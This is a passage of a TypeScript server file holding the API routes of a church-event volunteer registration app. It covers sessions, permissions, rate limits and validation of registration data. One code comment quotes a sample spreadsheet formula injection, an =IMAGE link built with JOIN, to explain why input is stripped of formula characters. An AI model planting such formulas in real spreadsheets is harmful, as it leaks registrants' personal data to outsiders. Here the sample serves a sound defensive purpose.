// Todas as rotas /api do app. Roda como função do Netlify (e no computador pelo Vite).

import { randomUUID } from 'node:crypto';
import { armazenamento, ErroConexao, ErroOcupado, VERSAO_SCRIPT_ATUAL, versaoDoScript, prepararArmazenamento, testarAppsScript, testarPlanilhaGoogle, type EstadoConexao, type Linha } from './armazenamento';
import { chaveParece, lerConexao, normalizarChave, salvarConexao } from './conexao';
import { timingSafeEqual, createHash } from 'node:crypto';
import {
  assinar, verificar, conferirSenha, gerarHashSenha, gerarSenhaProvisoria,
  cookieSessao, cookieSair, lerCookie, NOME_COOKIE, DURACAO_SESSAO,
} from './seguranca';
import {
  APARENCIA_PADRAO, CHEGADAS, CHEGADAS_SEXTA, DEMAIS_VAZIO, lerDemais, lerOrdemResumo, MENUS, PERFIL_ADMIN, PERFIL_VISUALIZADOR, PERMISSOES,
  STATUS, TIPOS_IDA, TIPOS_LISTA, TODAS_PERMISSOES, CAMPOS_IDENTIDADE, lerPermissoes,
  type Aparencia, type DadosInscricao, type Evento, type Inscricao, type Permissao, type Perfil,
  type PontoEmbarque, type Sessao, type TipoLista, type UsuarioPublico,
} from '../shared/tipos';
import {
  erroCelular, erroCPF, erroNascimento, erroNome, erroSenha, formatarCPF, formatarTelefone,
  lerDataBR, normalizarTexto, somenteDigitos,
} from '../shared/validacao';
import { LISTAS_INICIAIS, PONTOS_INICIAIS } from './dados-iniciais';
import { ELEMENTOS, FUNDOS_CAPA, fonteValida } from '../shared/identidade';
import { registrarVisitas, resumoVisitas } from './visitas';
import { contar, ipDe, passouDoLimite } from './limites';
import { TELAS_VISITA, TIPOS_VISITA, type EventoVisita } from '../shared/visitas';
import {
  camposDoEvento, erroCampoExtra, gerarChave, LOCAIS_CAMPO, TIPOS_CAMPO, tipoComOpcoes, valorParaPlanilha,
  type CampoExtra,
} from '../shared/campos';

class ErroHttp extends Error {
  constructor(public status: number, mensagem: string, public campos?: Record<string, string>) {
    super(mensagem);
  }
}

const resposta = (dados: unknown, status = 200, cabecalhos: Record<string, string> = {}) =>
  new Response(JSON.stringify(dados), {
    status,
    headers: { 'Content-Type': 'application/json; charset=utf-8', 'Cache-Control': 'no-store', ...cabecalhos },
  });

const agoraBR = () => new Date().toLocaleString('pt-BR', { timeZone: 'America/Sao_Paulo' });
const sim = (v: string | undefined) => (v ?? '').trim().toLowerCase() === 'sim';
/**
 * Tira do começo do texto os sinais que fazem a planilha tratar o valor como fórmula (= + - @).
 * Sem isso, alguém poderia digitar no formulário algo como =IMAGE("site?x="&JOIN(...))
 * e a planilha mandaria os dados para fora quando um organizador a abrisse.
 */
const semFormula = (t: string) => t.replace(/^[\s=+\-@]+/, '');
const limitar = (v: unknown, max = 120) => semFormula(normalizarTexto(String(v ?? ''))).slice(0, max);
const db = () => armazenamento();

// ---------------------------------------------------------------------------
// Leitura das configurações
// ---------------------------------------------------------------------------

function lerAparencia(linhas: Linha[]): Aparencia {
  const mapa = Object.fromEntries(linhas.map((l) => [l.chave, l.valor]));
  const a: Aparencia = { ...APARENCIA_PADRAO };
  for (const k of Object.keys(APARENCIA_PADRAO) as (keyof Aparencia)[]) {
    if (mapa[k] === undefined) continue;
    // Textos que podem ficar vazios de propósito (vazio = some da tela); os demais voltam ao padrão.
    const podeVazio = k.startsWith('inicio_') || ['subtitulo', 'texto_rodape', 'logo', 'link_grupo_padrao'].includes(k);
    if (mapa[k] === '' && !podeVazio) continue;
    (a as any)[k] = k === 'desfoque' ? Number(mapa[k]) || 0 : mapa[k];
  }
  // Compatibilidade: antes da Identidade visual, a faixa era só "mostrar ou não".
  if (mapa.elemento_capa === undefined && a.inicio_faixa === 'Não') a.elemento_capa = 'nenhum';
  return a;
}

function lerEvento(l: Linha): Evento {
  let horarios = [];
  try {
    horarios = JSON.parse(l.horarios_van || '[]');
  } catch {
    horarios = [];
  }
  return {
    id: l.id,
    nome: l.nome,
    data: l.data,
    local: l.local,
    regiao: l.regiao,
    situacao: l.situacao === 'Aberto' ? 'Aberto' : 'Fechado',
    horarios_van: Array.isArray(horarios) ? horarios : [],
    lugares_van: Number(l.lugares_van) || 14,
    aviso_inscricao: l.aviso_inscricao,
    aviso_volta: l.aviso_volta,
    link_grupo: l.link_grupo,
    demais_localidades: lerDemais(l.demais_localidades),
    criado_em: l.criado_em,
  };
}

function eventoParaLinha(e: Evento): Record<string, string> {
  return {
    ...Object.fromEntries(Object.entries(e).map(([k, v]) => [k, String(v ?? '')])),
    horarios_van: JSON.stringify(e.horarios_van),
    lugares_van: String(e.lugares_van),
    demais_localidades: JSON.stringify(e.demais_localidades),
  };
}

function lerListas(linhas: Linha[]): Record<TipoLista, string[]> {
  const r = Object.fromEntries(Object.keys(TIPOS_LISTA).map((t) => [t, [] as string[]])) as Record<TipoLista, string[]>;
  [...linhas]
    .sort((a, b) => Number(a.ordem) - Number(b.ordem))
    .forEach((l) => {
      if (l.tipo in r && l.valor) r[l.tipo as TipoLista].push(l.valor);
    });
  return r;
}

const lerPontos = (linhas: Linha[]): PontoEmbarque[] =>
  linhas.filter((l) => l.municipio && l.nome).map((l) => ({ municipio: l.municipio, nome: l.nome, ativo: l.ativo !== 'Não' }));

function lerCampos(linhas: Linha[]): CampoExtra[] {
  return linhas
    .filter((l) => l.id && l.chave && l.rotulo)
    .map((l) => ({
      id: l.id,
      chave: l.chave,
      evento_id: l.evento_id ?? '',
      local: (l.local in LOCAIS_CAMPO ? l.local : 'extra') as CampoExtra['local'],
      rotulo: l.rotulo,
      ajuda: l.ajuda ?? '',
      tipo: (l.tipo in TIPOS_CAMPO ? l.tipo : 'texto') as CampoExtra['tipo'],
      opcoes: (l.opcoes ?? '').split('\n').map((o) => o.trim()).filter(Boolean),
      obrigatorio: sim(l.obrigatorio),
      ativo: l.ativo !== 'Não',
      ordem: Number(l.ordem) || 0,
    }))
    .sort((a, b) => a.ordem - b.ordem);
}

function lerPerfis(linhas: Linha[]): Perfil[] {
  const perfis: Perfil[] = linhas
    .filter((l) => l.nome && l.nome !== PERFIL_ADMIN)
    .map((l) => ({
      nome: l.nome,
      permissoes: lerPermissoes(l.permissoes ?? ''),
      fixo: false,
    }));
  return [{ nome: PERFIL_ADMIN, permissoes: [...TODAS_PERMISSOES], fixo: true }, ...perfis];
}

// ---------------------------------------------------------------------------
// Primeira execução: cria perfis, listas, pontos e o administrador padrão.
// ---------------------------------------------------------------------------

let inicializado: { chave: string; p: Promise<void> } | null = null;

function inicializar(chave: string): Promise<void> {
  if (!inicializado || inicializado.chave !== chave) {
    inicializado = { chave, p: (async () => {
      const t = await db().lerVarias(['Perfis', 'Listas', 'Pontos', 'Usuarios']);
      if (!t.Perfis.length) {
        await db().adicionar('Perfis', [
          { nome: PERFIL_ADMIN, permissoes: TODAS_PERMISSOES.join(',') },
          { nome: PERFIL_VISUALIZADOR, permissoes: 'menu_resumo,menu_inscricoes,menu_vans,menu_consultar,menu_visitas' },
        ]);
      }
      if (!t.Listas.length) {
        const linhas: Record<string, string>[] = [];
        for (const [tipo, itens] of Object.entries(LISTAS_INICIAIS)) {
          itens.forEach((valor, i) => linhas.push({ tipo, valor, ordem: String(i + 1) }));
        }
        await db().adicionar('Listas', linhas);
      }
      if (!t.Pontos.length) {
        await db().adicionar(
          'Pontos',
          PONTOS_INICIAIS.map((p) => ({ municipio: p.municipio, nome: p.nome, ativo: 'Sim' })),
        );
      }
      const temAdmin = t.Usuarios.some((u) => u.perfil === PERFIL_ADMIN && sim(u.ativo));
      if (!temAdmin) {
        const login = loginEmergencia();
        const senha = process.env.ADMIN_SENHA_INICIAL ?? '';
        if (erroLogin(login) || erroSenha(senha)) {
          console.error('Nenhum administrador cadastrado: defina ADMIN_LOGIN e ADMIN_SENHA_INICIAL (8+ caracteres, letras e números).');
        } else if (!t.Usuarios.some((u) => loginDe(u) === login)) {
          await db().adicionar('Usuarios', [
            {
              login, cpf: '', nome: 'ADMINISTRADOR', perfil: PERFIL_ADMIN,
              senha_hash: await gerarHashSenha(senha), trocar_senha: 'Sim', tentativas: '0',
              bloqueado_ate: '', versao_sessao: '1', ativo: 'Sim', criado_em: agoraBR(),
            },
          ]);
        }
      }
    })().catch((e) => {
      inicializado = null;
      throw e;
    }) };
  }
  return inicializado.p;
}

// ---------------------------------------------------------------------------
// Sessão e permissões
// ---------------------------------------------------------------------------

interface SessaoInterna extends Sessao {
  linha: Linha;
}

// Estado da conexão desta requisição (definido em tratarRequisicao).
let estadoAtual: EstadoConexao = { modo: 'configuracao', origem: null, planilha_id: '', email: '' };

// ---- Login do painel: um nome de usuário (texto). Quem ainda não tem, entra com o CPF (só números), como antes.
const normalizarLogin = (t: unknown) => String(t ?? '').trim().toLowerCase();
const erroLogin = (t: string) =>
  /^[a-z0-9._-]{3,40}$/.test(t) ? '' : 'Use de 3 a 40 caracteres: letras sem acento, números, ponto, hífen ou sublinhado';
/** O login do usuário na planilha (coluna "login"; sem ela, o CPF só com números). */
const loginDe = (u: Linha) => normalizarLogin(u.login) || somenteDigitos(u.cpf ?? '');
const ehOLogin = (u: Linha, digitado: unknown) => {
  const d = normalizarLogin(digitado);
  if (!d) return false;
  if (normalizarLogin(u.login)) return normalizarLogin(u.login) === d;
  return !!u.cpf && somenteDigitos(u.cpf) === somenteDigitos(d) && somenteDigitos(d).length === 11;
};
/** Acesso de emergência: ADMIN_LOGIN (ou, como antes, ADMIN_CPF). */
const loginEmergencia = () => normalizarLogin(process.env.ADMIN_LOGIN) || somenteDigitos(process.env.ADMIN_CPF ?? '');
const ehLoginEmergencia = (digitado: unknown) => {
  const e = loginEmergencia();
  if (!e) return false;
  const d = normalizarLogin(digitado);
  return d === e || (/^\d{11}$/.test(e) && somenteDigitos(d) === e);
};

/** A planilha está fora do ar ou não configurada? (só então vale o acesso de emergência) */
async function planilhaFalhando(): Promise<boolean> {
  if (estadoAtual.modo === 'configuracao') return true;
  try {
    await db().ler('Usuarios');
    return false;
  } catch (e) {
    if (e instanceof ErroOcupado) return false; // só lotado, não fora do ar
    if (e instanceof ErroConexao) return true;
    throw e;
  }
}

async function sessaoAtual(req: Request): Promise<SessaoInterna | null> {
  // "u" = login; "cpf" = sessões abertas antes da troca para login em texto (continuam valendo).
  const token = verificar<{ u?: string; cpf?: string; v: string }>(lerCookie(req, NOME_COOKIE));
  if (!token) return null;
  if (token.v === 'cfg') {
    // Acesso de emergência: vale só enquanto não houver planilha funcionando.
    if (!ehLoginEmergencia(token.u ?? token.cpf) || !(await planilhaFalhando())) return null;
    return {
      login: loginEmergencia(), nome: 'ADMINISTRADOR (configuração)', perfil: PERFIL_ADMIN, permissoes: [],
      trocar_senha: false, configuracao: true, linha: {} as Linha,
    };
  }
  if (estadoAtual.modo === 'configuracao') return null;
  const { Usuarios, Perfis } = await db().lerVarias(['Usuarios', 'Perfis']);
  const u = token.u !== undefined
    ? Usuarios.find((x) => loginDe(x) === token.u)
    : Usuarios.find((x) => !!x.cpf && somenteDigitos(x.cpf) === token.cpf);
  if (!u || !sim(u.ativo) || (u.versao_sessao || '1') !== token.v) return null;
  const perfil = lerPerfis(Perfis).find((p) => p.nome === u.perfil);
  return {
    login: loginDe(u),
    nome: u.nome,
    perfil: u.perfil,
    permissoes: perfil?.permissoes ?? [],
    trocar_senha: sim(u.trocar_senha),
    linha: u,
  };
}

function exigir(s: SessaoInterna | null, ...permissoes: Permissao[]): SessaoInterna {
  if (!s) throw new ErroHttp(401, 'Sua sessão expirou. Entre novamente.');
  if (s.configuracao) throw new ErroHttp(403, 'Conecte a planilha primeiro.');
  if (s.trocar_senha) throw new ErroHttp(403, 'Troque sua senha antes de continuar.');
  if (permissoes.length && !permissoes.some((p) => s.permissoes.includes(p))) {
    throw new ErroHttp(403, 'Seu perfil não tem permissão para isso.');
  }
  return s;
}

/** Quem não é Administrador só pode dar acessos que o próprio perfil tem (evita alguém se promover). */
function conferirAlcance(s: SessaoInterna, perfil: Perfil) {
  if (s.perfil === PERFIL_ADMIN) return;
  if (perfil.nome === PERFIL_ADMIN || perfil.permissoes.some((p) => !s.permissoes.includes(p))) {
    throw new ErroHttp(403, `Você só pode dar acessos que o seu perfil também tem. Peça a um Administrador para usar o perfil "${perfil.nome}".`);
  }
}

/** Usuários Administradores só são alterados por outro Administrador. */
function protegerAdministrador(s: SessaoInterna, u: Linha) {
  if (u.perfil === PERFIL_ADMIN && s.perfil !== PERFIL_ADMIN) {
    throw new ErroHttp(403, 'Só um Administrador pode alterar outro Administrador.');
  }
}

const sessaoPublica = (s: SessaoInterna): Sessao => ({
  login: s.login, nome: s.nome, perfil: s.perfil, permissoes: s.permissoes, trocar_senha: s.trocar_senha,
  ...(s.configuracao ? { configuracao: true } : {}),
});

/** Só o perfil Administrador (ou o acesso de emergência) mexe na conexão da planilha. */
function exigirAdministrador(s: SessaoInterna | null): SessaoInterna {
  if (!s) throw new ErroHttp(401, 'Sua sessão expirou. Entre novamente.');
  if (s.configuracao) return s;
  if (s.trocar_senha) throw new ErroHttp(403, 'Troque sua senha antes de continuar.');
  if (s.perfil !== PERFIL_ADMIN) throw new ErroHttp(403, 'Só o perfil Administrador pode mexer na conexão da planilha.');
  return s;
}

// Limite de tentativas do acesso de emergência (por instância).
const tentativasEmergencia = { n: 0, ate: 0 };

/** Confere login e senha inicial das variáveis do Netlify sem vazar tempo de comparação. */
function confereEmergencia(login: string, senha: string): boolean {
  const esperado = process.env.ADMIN_SENHA_INICIAL ?? '';
  if (!loginEmergencia() || erroSenha(esperado)) return false;
  const h = (v: string) => createHash('sha256').update(v).digest();
  return timingSafeEqual(h(senha), h(esperado)) && ehLoginEmergencia(login);
}

/** Aceita o ID puro ou o endereço inteiro da planilha. */
function extrairIdPlanilha(v: unknown): string {
  const t = String(v ?? '').trim();
  const m = /\/d\/([a-zA-Z0-9_-]{20,})/.exec(t);
  return m ? m[1] : /^[a-zA-Z0-9_-]{20,}$/.test(t) ? t : '';
}

// Limites contra robôs e adivinhação (valem para todas as cópias do servidor; ver server/limites.ts).
const MIN = 60_000;
const LIMITE_CONSULTA_CPF = 8; // datas de nascimento erradas para um mesmo CPF, em 15 min
const LIMITE_CONSULTA_IP = 60; // consultas de um mesmo endereço de internet, em 10 min
const LIMITE_INSCRICAO_IP = 60; // inscrições novas de um mesmo endereço de internet, em 10 min
// (generosos: numa igreja muita gente usa o mesmo Wi-Fi, e as operadoras de celular dividem endereços)

/** O que o voluntário recebe da própria inscrição, com o link do grupo (só para quem se inscreveu). */
const respostaVoluntario = (l: Linha | Record<string, string>, evento: Evento, aparencia: Aparencia) => ({
  ...inscricaoParaVoluntario(l as Linha),
  link_grupo: evento.link_grupo || aparencia.link_grupo_padrao || '',
});

// ---------------------------------------------------------------------------
// Validação da inscrição (o servidor nunca confia no que vem do site)
// ---------------------------------------------------------------------------

function validarInscricao(
  d: Partial<DadosInscricao>,
  evento: Evento,
  listas: Record<TipoLista, string[]>,
  pontos: PontoEmbarque[],
  campos: CampoExtra[] = [],
  /** Inscrição avulsa do Administrador: sem o bloqueio de menores de 18 e com os dados da igreja opcionais. */
  avulsa = false,
): Record<string, string> {
  const erros: Record<string, string> = {};
  const r: Record<string, string> = {};
  const marcar = (campo: string, msg: string) => msg && (erros[campo] = msg);

  r.nome = limitar(d.nome).toUpperCase();
  marcar('nome', erroNome(r.nome));
  r.sexo = d.sexo === 'M' || d.sexo === 'F' ? d.sexo : '';
  marcar('sexo', r.sexo ? '' : 'Escolha o sexo');
  r.whatsapp = formatarTelefone(String(d.whatsapp ?? ''));
  marcar('whatsapp', erroCelular(r.whatsapp));
  r.cpf = formatarCPF(String(d.cpf ?? ''));
  marcar('cpf', erroCPF(r.cpf));
  r.nascimento = String(d.nascimento ?? '').slice(0, 10);
  marcar('nascimento', erroNascimento(r.nascimento, evento.data, !avulsa));

  r.voluntario = d.voluntario === 'Sim' || d.voluntario === 'Não' ? d.voluntario : '';
  marcar('voluntario', r.voluntario ? '' : 'Responda se já é voluntário');
  r.equipe = r.voluntario === 'Sim' ? limitar(d.equipe) : '';
  if (r.voluntario === 'Sim' && !listas.equipe.includes(r.equipe)) marcar('equipe', 'Escolha sua equipe');

  // Na inscrição avulsa os dados da igreja podem ficar em branco; o que for preenchido ainda é conferido.
  const igrejaObrigatoria = !avulsa;
  r.igreja = limitar(d.igreja).toUpperCase();
  if (igrejaObrigatoria) marcar('igreja', r.igreja ? '' : 'Informe o nome da sua igreja');
  r.municipio_igreja = limitar(d.municipio_igreja);
  if (igrejaObrigatoria || r.municipio_igreja) {
    marcar('municipio_igreja', listas.municipio_igreja.includes(r.municipio_igreja) ? '' : 'Escolha o município');
  }
  r.pastor = limitar(d.pastor).toUpperCase();
  if (igrejaObrigatoria) marcar('pastor', r.pastor ? '' : 'Informe o nome do pastor');
  r.celular_pastor = formatarTelefone(String(d.celular_pastor ?? ''));
  marcar('celular_pastor', erroCelular(r.celular_pastor, igrejaObrigatoria));
  r.funcao_igreja = limitar(d.funcao_igreja);
  if (igrejaObrigatoria || r.funcao_igreja) {
    marcar('funcao_igreja', listas.funcao_igreja.includes(r.funcao_igreja) ? '' : 'Escolha sua função');
  }

  const pontosAtivos = pontos.filter((p) => p.ativo);
  r.tipo_ida = limitar(d.tipo_ida);
  r.horario_van_ida = '';
  r.municipio_embarque = '';
  r.ponto_embarque = '';
  r.chegada = '';
  if (r.tipo_ida === TIPOS_IDA.van) {
    const h = evento.horarios_van.find((x) => x.hora === d.horario_van_ida);
    if (!h) marcar('horario_van_ida', 'Escolha o horário da van');
    else {
      r.horario_van_ida = h.hora;
      r.chegada = h.chegada;
    }
    r.municipio_embarque = limitar(d.municipio_embarque);
    r.ponto_embarque = limitar(d.ponto_embarque, 200);
    if (!pontosAtivos.some((p) => p.municipio === r.municipio_embarque)) marcar('municipio_embarque', 'Escolha o município');
    else if (!pontosAtivos.some((p) => p.municipio === r.municipio_embarque && p.nome === r.ponto_embarque)) {
      marcar('ponto_embarque', 'Escolha o ponto de embarque');
    }
  } else if (r.tipo_ida === TIPOS_IDA.propriaSexta) {
    r.chegada = CHEGADAS_SEXTA.includes(d.chegada as any) ? String(d.chegada) : '';
    marcar('chegada', r.chegada ? '' : 'Escolha o horário de chegada');
  } else if (r.tipo_ida === TIPOS_IDA.propriaSabado) {
    r.chegada = CHEGADAS.sabadoCedo;
  } else {
    marcar('tipo_ida', 'Escolha como vai chegar');
  }
  r.dia_chegada = r.chegada ? (r.chegada === CHEGADAS.sabadoCedo ? 'SÁBADO' : 'SEXTA') : '';

  r.volta_van = d.volta_van === 'Sim' || d.volta_van === 'Não' ? d.volta_van : '';
  marcar('volta_van', r.volta_van ? '' : 'Responda se vai voltar de van');
  r.municipio_desembarque = r.volta_van === 'Sim' ? limitar(d.municipio_desembarque) : '';
  if (r.volta_van === 'Sim' && !pontosAtivos.some((p) => p.municipio === r.municipio_desembarque)) {
    marcar('municipio_desembarque', 'Escolha onde vai descer');
  }

  const permitidas = new Set([...listas.habilidade, 'Outras']);
  const habilidades = Array.isArray(d.habilidades) ? d.habilidades.filter((h) => permitidas.has(h)) : [];
  r.habilidades = [...new Set(habilidades)].join(', ');
  marcar('habilidades', habilidades.length ? '' : 'Escolha pelo menos uma habilidade');
  r.outra_habilidade = habilidades.includes('Outras') ? limitar(d.outra_habilidade).toUpperCase() : '';
  if (habilidades.includes('Outras') && !r.outra_habilidade) marcar('outra_habilidade', 'Escreva qual é a habilidade');

  // Perguntas extras criadas pela organização
  const extras = (d.extras && typeof d.extras === 'object' ? d.extras : {}) as Record<string, unknown>;
  for (const c of camposDoEvento(campos, evento.id)) {
    const bruto = extras[c.chave];
    const valor = Array.isArray(bruto) ? bruto.map(String) : bruto === undefined || bruto === null ? '' : String(bruto);
    marcar(c.chave, erroCampoExtra(c, valor));
    r[c.chave] = semFormula(valorParaPlanilha(c, valor));
  }

  r.aceite_lgpd = d.aceite_lgpd === true ? 'Sim' : '';
  marcar('aceite_lgpd', r.aceite_lgpd ? '' : 'É preciso concordar com o uso dos dados');

  if (Object.keys(erros).length) throw new ErroHttp(422, 'Confira os campos destacados.', erros);
  return r;
}

/** O que o voluntário vê da própria inscrição. */
function inscricaoParaVoluntario(l: Linha) {
  const { _linha, van_ida, van_volta, observacao_admin, ...resto } = l;
  return { ...resto, habilidades_lista: (l.habilidades || '').split(',').map((h) => h.trim()).filter(Boolean) };
}

function inscricaoParaPainel(l: Linha, verDadosPessoais: boolean): Inscricao {
  const { _linha, ...resto } = l;
  const r = resto as unknown as Inscricao;
  if (!verDadosPessoais) {
    r.cpf = r.cpf ? `***.${somenteDigitos(r.cpf).slice(3, 6)}.***-**` : '';
    r.nascimento = '';
  }
  return r;
}

const mesmoCPF = (a: string, b: string) => somenteDigitos(a) === somenteDigitos(b);

async function carregarBase() {
  const t = await db().lerVarias(['Config', 'Eventos', 'Listas', 'Pontos', 'Campos']);
  return {
    campos: lerCampos(t.Campos),
    aparencia: lerAparencia(t.Config),
    eventos: t.Eventos.filter((e) => e.id).map(lerEvento),
    listas: lerListas(t.Listas),
    pontos: lerPontos(t.Pontos),
  };
}

function buscarEvento(eventos: Evento[], id: unknown) {
  const e = eventos.find((x) => x.id === id);
  if (!e) throw new ErroHttp(404, 'Evento não encontrado. Recarregue a página.');
  return e;
}

// ---------------------------------------------------------------------------
// Rotas
// ---------------------------------------------------------------------------

async function validarConexaoRecebida(corpo: any) {
  if (corpo.metodo === 'appsscript') return validarAppsScriptRecebido(corpo);
  const erros: Record<string, string> = {};
  const planilha_id = extrairIdPlanilha(corpo.planilha_id);
  const email = String(corpo.email ?? '').trim();
  let chave = String(corpo.chave ?? '').trim();
  if (!planilha_id) erros.planilha_id = 'Cole o endereço da planilha ou o ID (o trecho entre /d/ e /edit).';
  if (!/^[^@\s]+@[^@\s]+\.iam\.gserviceaccount\.com$/.test(email)) erros.email = 'Use o e-mail da conta de serviço (termina com iam.gserviceaccount.com).';
  if (chave) {
    chave = normalizarChave(chave);
    if (!chaveParece(chave)) erros.chave = 'A chave precisa começar com -----BEGIN PRIVATE KEY-----. Envie o arquivo JSON.';
  } else {
    // Sem chave nova: reaproveita a salva, desde que seja da mesma conta de serviço.
    const salva = await lerConexao();
    if (salva && salva.email === email) chave = salva.chave;
    else erros.chave = 'Envie o arquivo JSON da chave (ou cole a chave privada).';
  }
  if (Object.keys(erros).length) throw new ErroHttp(422, 'Confira os campos destacados.', erros);
  return { metodo: 'conta_servico' as const, url: '', planilha_id, email, chave };
}

async function validarAppsScriptRecebido(corpo: any) {
  const erros: Record<string, string> = {};
  const url = String(corpo.url ?? '').trim();
  let token = String(corpo.token ?? '').trim();
  if (!/^https:\/\/script\.google\.com\/macros\/(a\/[\w.-]+\/)?s\/[\w-]+\/exec$/.test(url)) {
    erros.url = 'Cole a URL do App da Web: começa com https://script.google.com/macros/s/ e termina em /exec.';
  }
  if (token) {
    if (!/^[A-Za-z0-9]{32,128}$/.test(token)) erros.token = 'Token inválido. Copie o código do script de novo pelo painel.';
  } else {
    // Sem token novo: reaproveita o salvo, se for o mesmo script.
    const salva = await lerConexao();
    if (salva?.metodo === 'appsscript' && salva.url === url) token = salva.chave;
    else erros.token = 'Clique em "Copiar código do script", cole na planilha e implante: o token vai junto.';
  }
  if (Object.keys(erros).length) throw new ErroHttp(422, 'Confira os campos destacados.', erros);
  return { metodo: 'appsscript' as const, url, planilha_id: '', email: '', chave: token };
}

async function testarComMensagem(c: { metodo: 'appsscript' | 'conta_servico'; url: string; planilha_id: string; email: string; chave: string }) {
  try {
    if (c.metodo === 'appsscript') return await testarAppsScript(c.url, c.chave);
    return { titulo: await testarPlanilhaGoogle(c.planilha_id, c.email, c.chave), id: c.planilha_id };
  } catch (e) {
    if (e instanceof ErroConexao) throw new ErroHttp(422, e.message);
    throw e;
  }
}

type Contexto = { req: Request; url: URL; corpo: any; seguro: boolean };
type Rota = (c: Contexto) => Promise<Response>;

const rotas: Record<string, Rota> = {
  // ----------------------------------------------------------------- público
  'GET /publico': async ({ req }) => {
    const base = await carregarBase();
    const ontem = new Date(Date.now() - 2 * 86400_000).toISOString().slice(0, 10);
    // O link do grupo de WhatsApp só vai para quem se inscreveu (nas respostas da inscrição).
    // Quem está logado no painel e cuida da aparência recebe o link padrão para poder editá-lo.
    const verLinks = lerCookie(req, NOME_COOKIE)
      ? (await sessaoAtual(req).catch(() => null))?.permissoes.includes('menu_aparencia') ?? false
      : false;
    const eventos = base.eventos
      .filter((e) => e.situacao === 'Aberto' || e.data >= ontem)
      .sort((a, b) => a.data.localeCompare(b.data))
      .map(({ criado_em, link_grupo, ...e }) => ({ ...e, link_grupo: '', demais_localidades: DEMAIS_VAZIO }));
    const aparencia = verLinks ? base.aparencia : { ...base.aparencia, link_grupo_padrao: '' };
    return resposta(
      { ...base, aparencia, eventos, pontos: base.pontos.filter((p) => p.ativo), campos: base.campos.filter((c) => c.ativo) },
      200,
      { 'Cache-Control': verLinks ? 'no-store' : 'no-cache' },
    );
  },



  'POST /inscricao/consultar': async ({ req, corpo }) => {
    const cpf = somenteDigitos(corpo.cpf);
    if (erroCPF(cpf)) throw new ErroHttp(422, erroCPF(cpf), { cpf: erroCPF(cpf) });
    const [porCpf, porIp] = await Promise.all([
      passouDoLimite('consulta-cpf', cpf, LIMITE_CONSULTA_CPF),
      contar('consulta-ip', ipDe(req), LIMITE_CONSULTA_IP, 10 * MIN),
    ]);
    if (porCpf || porIp.bloqueado) throw new ErroHttp(429, 'Muitas tentativas. Aguarde 15 minutos ou procure a organização.');
    const nasc = lerDataBR(corpo.nascimento ?? '');
    if (!nasc) throw new ErroHttp(422, 'Data de nascimento inválida', { nascimento: 'Confira a data' });
    const base = await carregarBase();
    const evento = buscarEvento(base.eventos, corpo.evento_id);
    const inscricoes = await db().ler('Inscricoes');
    const doCpf = inscricoes.filter((i) => i.evento_id === evento.id && mesmoCPF(i.cpf, cpf));
    const existente = doCpf.find((i) => i.status !== 'Cancelada') ?? doCpf[doCpf.length - 1];
    if (existente) {
      if (somenteDigitos(existente.nascimento) !== somenteDigitos(corpo.nascimento)) {
        await contar('consulta-cpf', cpf, LIMITE_CONSULTA_CPF, 15 * MIN);
        return resposta({ situacao: 'conflito' });
      }
      if (existente.status !== 'Cancelada') {
        return resposta({
          situacao: 'existente',
          inscricao: respostaVoluntario(existente, evento, base.aparencia),
          token: assinar({ id: existente.id }, 2 * 60 * 60),
        });
      }
    }
    if (evento.situacao !== 'Aberto') return resposta({ situacao: 'encerrado' });
    const erroIdade = erroNascimento(corpo.nascimento, evento.data);
    if (erroIdade) throw new ErroHttp(422, erroIdade, { nascimento: erroIdade });
    if (existente) {
      // Está cancelada (só a própria pessoa cancela): volta reaproveitando a mesma linha.
      return resposta({
        situacao: 'reativar',
        inscricao: inscricaoParaVoluntario(existente), // sem o link do grupo: ainda não está inscrita
        token: assinar({ id: existente.id, reativar: true }, 2 * 60 * 60),
      });
    }
    return resposta({ situacao: 'nova' });
  },

  'POST /inscricao': async ({ req, corpo }) => {
    if (corpo.site) return resposta({ ok: true }); // campo armadilha para robôs
    const ip = ipDe(req);
    if (await passouDoLimite('inscricao-ip', ip, LIMITE_INSCRICAO_IP)) {
      throw new ErroHttp(429, 'Muitas inscrições enviadas desta internet. Aguarde alguns minutos ou procure a organização.');
    }
    const base = await carregarBase();
    const evento = buscarEvento(base.eventos, corpo.evento_id);
    if (evento.situacao !== 'Aberto') throw new ErroHttp(409, 'As inscrições deste evento estão encerradas.');
    const dados = validarInscricao(corpo.dados ?? {}, evento, base.listas, base.pontos, base.campos);
    const idCliente = /^[0-9a-f-]{36}$/i.test(corpo.id_cliente ?? '') ? corpo.id_cliente : randomUUID();

    const jaFeita = (l: Record<string, string>) => resposta({ inscricao: respostaVoluntario(l, evento, base.aparencia), token: assinar({ id: l.id }, 7200) });
    const duplicada = () => new ErroHttp(409, 'Este CPF já tem inscrição neste evento. Volte ao início para ver ou editar.');

    const agora = agoraBR();
    const linha: Record<string, string> = {
      ...dados,
      id: idCliente,
      evento_id: evento.id,
      criado_em: agora,
      atualizado_em: agora,
      status: 'Pendente',
      van_ida: '',
      van_volta: '',
      observacao_admin: '',
    };
    // Uma única ida à planilha: confere e grava de uma vez (dentro da trava do script).
    // - mesmo código de envio já gravado (a internet caiu e o site tentou de novo): devolve o que já existe;
    // - mesmo CPF com inscrição ativa neste evento: recusa. Uma inscrição cancelada não impede uma nova.
    const r = await db().adicionarUnico('Inscricoes', linha, [
      { colunas: ['id'] },
      { colunas: ['evento_id', 'cpf'], exceto: { coluna: 'status', valor: 'Cancelada' } },
    ]);
    if (!r.ok) {
      if (r.regra === 0) return jaFeita(r.existente);
      throw duplicada();
    }
    await contar('inscricao-ip', ip, LIMITE_INSCRICAO_IP, 10 * MIN); // só conta as que entraram de fato
    return resposta({ inscricao: respostaVoluntario(linha, evento, base.aparencia), token: assinar({ id: linha.id }, 7200) }, 201);
  },

  'PUT /inscricao': async ({ corpo }) => {
    const t = verificar<{ id: string }>(corpo.token);
    if (!t) throw new ErroHttp(401, 'Seu acesso expirou. Volte ao início e informe CPF e nascimento de novo.');
    const base = await carregarBase();
    const inscricoes = await db().lerFresco('Inscricoes');
    const atual = inscricoes.find((i) => i.id === t.id);
    if (!atual || atual.status === 'Cancelada') throw new ErroHttp(404, 'Inscrição não encontrada.');
    const evento = buscarEvento(base.eventos, atual.evento_id);
    if (evento.situacao !== 'Aberto') throw new ErroHttp(409, 'As inscrições estão encerradas. Procure a organização para alterar.');
    const dados = validarInscricao({ ...corpo.dados, cpf: atual.cpf, nascimento: atual.nascimento }, evento, base.listas, base.pontos, base.campos);
    const linha = { ...atual, ...dados, atualizado_em: agoraBR() };
    delete (linha as any)._linha;
    await db().atualizar('Inscricoes', Number(atual._linha), linha);
